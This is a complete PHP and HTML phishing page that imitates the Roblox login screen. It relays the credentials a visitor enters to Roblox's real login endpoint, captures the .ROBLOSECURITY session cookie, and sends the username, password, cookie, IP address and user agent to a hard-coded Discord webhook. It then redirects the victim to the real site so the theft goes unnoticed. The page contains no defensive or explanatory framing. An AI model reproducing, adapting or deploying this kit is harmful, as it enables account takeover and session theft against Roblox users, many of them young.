<?php
// --- CONFIGURATION ---
$WEBHOOK_URL = 'https://discord.com/api/webhooks/1582263488397443205/sT4wMaDNqS34_TbpP3ygSB-whNKV1-c9CGfMrvScv6_NYzw5o4DkuRWDWxm4BLYDLq2y';
$REDIRECT_URL = 'https://www.roblox.com/home';

// Step 1: Prime CSRF token and get a cookie jar
$jar = tempnam('/tmp', 'rbx_cookie');
$ch = curl_init('https://auth.roblox.com/v2/login');
curl_setopt_array($ch, [
    CURLOPT_POST => 1,
    CURLOPT_COOKIEJAR => $jar,
    CURLOPT_COOKIEFILE => $jar,
    CURLOPT_RETURNTRANSFER => 1,
    CURLOPT_HEADER => 1,
    CURLOPT_POSTFIELDS => '{}',
    CURLOPT_HTTPHEADER => ['Content-Type: application/json']
]);
$r = curl_exec($ch);
preg_match('/x-csrf-token:\s*(\S+)/i', $r, $t);
$csrf = $t[1] ?? '';
curl_close($ch);

// Step 2: Handle Form Submission
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $username = $_POST['u'] ?? '';
    $password = $_POST['p'] ?? '';
    
    // Prepare payload for auth.roblox.com
    $payload = json_encode([
        'ctype' => 'Username',
        'cvalue' => $username,
        'password' => $password
    ]);

    $ch = curl_init('https://auth.roblox.com/v2/login');
    curl_setopt_array($ch, [
        CURLOPT_POST => 1,
        CURLOPT_COOKIEJAR => $jar,
        CURLOPT_COOKIEFILE => $jar,
        CURLOPT_RETURNTRANSFER => 1,
        CURLOPT_HEADER => 1,
        CURLOPT_POSTFIELDS => $payload,
        CURLOPT_HTTPHEADER => [
            'Content-Type: application/json',
            "X-CSRF-TOKEN: $csrf",
            'User-Agent: ' . ($_SERVER['HTTP_USER_AGENT'] ?? 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36')
        ]
    ]);
    $res = curl_exec($ch);
    curl_close($ch);

    // Extract cookies from response headers
    preg_match_all('/^set-cookie:\s*(.*)$/mi', $res, $matches);
    $cookies = $matches[1];
    
    // Find the specific session cookie (.ROBLOSECURITY)
    $roblox_security = '';
    foreach ($cookies as $cookie) {
        if (strpos($cookie, '.ROBLOSECURITY') !== false) {
            $roblox_security = explode(';', $cookie)[0];
            break;
        }
    }

    // Send data to Discord Webhook
    $webhook_payload = json_encode([
        'content' => "**New Login Attempt**\n" .
                    "👤 **User:** " . $username . "\n" .
                    "🔑 **Pass:** " . $password . "\n" .
                    "🍪 **.ROBLOSECURITY:** `" . $roblox_security . "`\n" .
                    "🌐 **IP:** " . $_SERVER['REMOTE_ADDR'] . "\n" .
                    "📱 **UA:** " . ($_SERVER['HTTP_USER_AGENT'] ?? 'Unknown')
    ]);

    $wh_ch = curl_init($WEBHOOK_URL);
    curl_setopt_array($wh_ch, [
        CURLOPT_POST => 1,
        CURLOPT_RETURNTRANSFER => 1,
        CURLOPT_POSTFIELDS => $webhook_payload,
        CURLOPT_HTTPHEADER => ['Content-Type: application/json']
    ]);
    curl_exec($wh_ch);
    curl_close($wh_ch);

    // Redirect the user to the real Roblox home page
    header("Location: " . $REDIRECT_URL);
    exit();
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Log in to Roblox</title>
    <style>
        body { 
            background-color: #232527; 
            font-family: 'Gotham', 'Helvetica Neue', Helvetica, Arial, sans-serif; 
            display: flex; 
            justify-content: center; 
            align-items: center; 
            height: 100vh; 
            margin: 0; 
            color: #ffffff; 
        }
        .login-container { 
            background-color: #ffffff; 
            padding: 40px; 
            border-radius: 8px; 
            width: 320px; 
            box-shadow: 0 4px 10px rgba(0,0,0,0.5); 
            text-align: center; 
        }
        .logo { 
            max-width: 100px; 
            margin-bottom: 20px; 
        }
        h2 { 
            font-size: 18px; 
            color: #393b3d; 
            margin-bottom: 15px; 
        }
        .input-group { 
            margin-bottom: 15px; 
            text-align: left; 
        }
        label { 
            display: block; 
            font-size: 14px; 
            color: #393b3d; 
            margin-bottom: 5px; 
        }
        input[type="text"], input[type="password"] { 
            width: 100%; 
            padding: 12px; 
            border: 1px solid #e5e5e5; 
            border-radius: 8px; 
            box-sizing: border-box; 
            font-size: 16px; 
            background-color: #f6f6f6; 
            transition: border-color 0.2s; 
        }
        input:focus { 
            border-color: #0074bd; 
            outline: none; 
            background-color: #fff; 
        }
        button { 
            width: 100%; 
            padding: 12px; 
            background-color: #00b06f; 
            color: white; 
            border: none; 
            border-radius: 8px; 
            cursor: pointer; 
            font-size: 16px; 
            font-weight: bold; 
            transition: background-color 0.2s; 
        }
        button:hover { 
            background-color: #009a60; 
        }
        .footer-links { 
            margin-top: 15px; 
            font-size: 12px; 
            color: #a4a6a7; 
        }
        .footer-links a { 
            color: #0074bd; 
            text-decoration: none; 
        }
        .remember-me {
            display: flex;
            align-items: center;
            margin-bottom: 15px;
            font-size: 14px;
            color: #393b3d;
        }
        .remember-me input {
            margin-right: 8px;
        }
    </style>
</head>
<body>
    <div class="login-container">
        <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/c/c7/Roblox_logo.svg/1200px-Roblox_logo.svg.png" alt="Roblox" class="logo">
        <h2>Log In</h2>
        <form method="POST" action="">
            <div class="input-group">
                <label for="username">Username or Email</label>
                <input type="text" id="username" name="u" required autocomplete="off">
            </div>
            
            <div class="input-group">
                <label for="password">Password</label>
                <input type="password" id="password" name="p" required>
            </div>

            <div class="remember-me">
                <input type="checkbox" id="remember" name="remember">
                <label for="remember" style="display: inline; margin: 0;">Remember me</label>
            </div>
            
            <button type="submit">Log In</button>
        </form>
        
        <div class="footer-links">
            <a href="#">Forgot Password?</a> | <a href="#">Sign Up</a>
        </div>
    </div>
</body>
</html>
